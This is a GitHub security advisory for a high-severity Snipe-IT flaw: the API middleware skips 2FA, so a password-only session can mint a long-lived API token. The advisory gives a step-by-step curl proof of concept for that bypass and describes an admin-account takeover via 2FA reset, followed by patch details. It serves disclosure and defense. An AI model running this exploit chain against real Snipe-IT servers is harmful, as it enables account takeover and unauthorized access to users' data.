---
id: "ghsa-hxcx-9h4f-42xx"
title: "GHSA-hxcx-9h4f-42xx: Snipe-IT: 2FA bypass via the API token flow"
aliases:
  - "GHSA-hxcx-9h4f-42xx"
  - "CVE-2026-63493"
order: 79739075
ghsa:
  id: "GHSA-hxcx-9h4f-42xx"
  severity: "HIGH"
  published: "2026-09-24T16:38:27Z"
  modified: "2026-09-24T16:38:28Z"
  ecosystems:
    - "Packagist"
  packages:
    - "snipe/snipe-it"
  cwes:
    - "CWE-288"
---

# GHSA-hxcx-9h4f-42xx: Snipe-IT: 2FA bypass via the API token flow

| Field | Value |
| --- | --- |
| Advisory | GHSA-hxcx-9h4f-42xx |
| Aliases | CVE-2026-63493 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-288](https://cwe.mitre.org/data/definitions/288.html) |
| Published | 2026-09-24T16:38:27Z |
| Modified | 2026-09-24T16:38:28Z |
| Reviewed by GitHub | 2026-09-24T16:38:27Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | snipe/snipe-it | introduced 0, fixed 8.7.0 |  |

## Details

##### Impact

An attacker who knows a victim's password fully bypasses that account's 2FA and obtains a persistent token with full API access as the user (read and write across the user's permissions, including admin if the victim is an admin).

The token is an API credential, not a web/UI session (using it on web routes redirects to `/login`), but the REST API covers essentially the whole application. If the victim is an admin, the token can also call the admin `users/two_factor_reset` endpoint, which is in the same un-gated API surface, to clear the account's enrolled 2FA. The next login is then forced to re-enroll a second factor, which the password-holding attacker can complete with their own device, taking over the account's web access and locking the legitimate user out.

##### Summary:

2FA is enforced only by the `web` middleware group, not the `api` group, and the personal-access-token endpoint is in the `api` group. A session that has passed the password check but not the 2FA can mint a persistent API token and use it for full API access. 


##### Details:

`CheckForTwoFactor` is in the `web` group but not the `api` group:

    // app/Http/Kernel.php
    'web' => [ ..., CheckForTwoFactor::class, CreateFreshApiToken::class, ... ],
    'api' => [ 'auth:api', EnforceApiUserAgent::class, ... ],   // no CheckForTwoFactor

Two consequences:

1. `/two-factor` is exempt from the check, and `CreateFreshApiToken` runs right after it in the web group:

    // app/Http/Middleware/CheckForTwoFactor.php
    public const IGNORE_ROUTES = ['two-factor', 'two-factor-enroll', 'setup', 'logout'];

So a password-authenticated session that lands on `/two-factor` (before entering a code) is let through and gets issued the Passport `snipeit_passport_token` cookie.

2. The token endpoint is in the `api` group, which never checks 2FA, gated only by `self.api`:

    // routes/api.php -> Api\ProfileController::createApiToken (line 98)
    if (! Gate::allows('self.api')) { ... }   // the only gate; no 2FA check

Login authenticates on the password alone (`LoginController::login` calls `Auth::login`). 2FA is enforced only by `web` middleware on later page loads. So between a correct password and a completed second factor the session is already authenticated, can grab the Passport cookie via `/two-factor`, and can call the token endpoint over the `api` group. The token is long-lived (40-year expiry by default) and grants full API access as the user.


##### Proof of concept:

Setup: an account with 2FA enabled and the `self.api` permission (the permission that governs API access, so any account meant to use the API has it). The attacker has the password but not the TOTP device, and never completes the second factor.

    HOST=https://snipeit.example.com/
    USER=victim
    PASS='victim-password'

    # 1. log in with the password only. Every web page now redirects to
    #    /two-factor until a code is entered. never enter one.
    csrf=$(curl -s -c cookies.txt "$HOST/login" \
           | grep -oP 'name="_token" value="\K[^"]+')
    curl -s -b cookies.txt -c cookies.txt "$HOST/login" \
         --data-urlencode "_token=$csrf" \
         --data-urlencode "username=$USER" \
         --data-urlencode "password=$PASS" -o /dev/null

    # 2. GET /two-factor with no code. It is exempt from the 2FA check, so
    #    CreateFreshApiToken issues the snipeit_passport_token cookie.
    curl -s -b cookies.txt -c cookies.txt "$HOST/two-factor" -o /dev/null
    grep -q snipeit_passport_token cookies.txt && echo "[2] Passport cookie issued, no code"

    # 3. mint a persistent token over the api group (no 2FA check). Passport's
    #    cookie guard wants the session's own XSRF token echoed as a header,
    #    which our session already holds.
    xsrf=$(awk '/XSRF-TOKEN/{print $7}' cookies.txt | tail -1)
    xsrf=$(printf '%b' "${xsrf//%/\\x}")
    pat=$(curl -s -b cookies.txt "$HOST/api/v1/account/personal-access-tokens" \
          -X POST -H "Accept: application/json" -H "X-XSRF-TOKEN: $xsrf" \
          --data-urlencode "name=poc" | jq -r '.payload.token')
    echo "[3] token: $pat"

    # 4. use the Bearer token against a real endpoint. /users/me returns the
    #    victim's own account, proving the token acts as the victim with 2FA
    #    never completed. (If the victim is an admin, the same token reaches the
    #    whole API, e.g. GET /api/v1/users returns the full user directory.)
    curl -s "$HOST/api/v1/users/me" \
         -H "Authorization: Bearer $pat" -H "Accept: application/json"

Step 3 returns a token with no code ever submitted, and step 4 returns the victim's own account (`{"id":1,"username":"victim","email":...}`). Meanwhile the same session is still blocked from every web page until 2FA is completed, which shows the `api` group simply never enforces it.

#### Patches

Fixed in commit 87c362962a via PR #19294 (FD-56499). The fix adds a new API-side middleware, `EnforceApiTwoFactorEnrollment`, registered on the `api` middleware group after `auth:api`. The new middleware answers the question "does this token's owner have a second factor enrolled at all?", which is orthogonal to the session-scoped `2fa_authed` flag that `CheckForTwoFactor` relies on. Behavior:

- Passes through when there's no authenticated user (leaves the standard `auth:api` 401 in place).
- Passes through when `two_factor_enabled` is disabled in settings.
- Under optional mode (`two_factor_enabled = '1'`), only enforces on users who explicitly set `two_factor_optin = '1'`, matching the web-side behavior and preserving legacy PATs for users who never opted in.
- Under required mode (`two_factor_enabled = '2'`), enforces regardless of optin.
- Blocks with 403 + `Helper::formatStandardApiResponse('error', null, trans('auth/message.two_factor.please_enroll'))` when the token owner's `two_factor_enrolled != '1'`.

Regression coverage lives in `tests/Feature/Authentication/EnforceApiTwoFactorEnrollmentTest.php`.

##### Credit

Reported first by [colinthebomb1](https://github.com/colinthebomb1) and [Theebanbabu](https://github.com/Theebanbabu), followup confirmation report by SRT at submersion [SRT@submersion.ai](mailto:SRT@submersion.ai).

## References

- WEB: <https://github.com/grokability/snipe-it/security/advisories/GHSA-hxcx-9h4f-42xx>
- WEB: <https://github.com/grokability/snipe-it/pull/19294>
- WEB: <https://github.com/grokability/snipe-it/commit/87c362962a670f427be071850b218e43eff5d08e>
- WEB: <https://github.com/grokability/snipe-it/commit/c4ea7db51ca80bf11b1d04fbe46e4a64f54dc780>
- PACKAGE: <https://github.com/grokability/snipe-it>
- WEB: <https://github.com/grokability/snipe-it/releases/tag/v8.7.0>
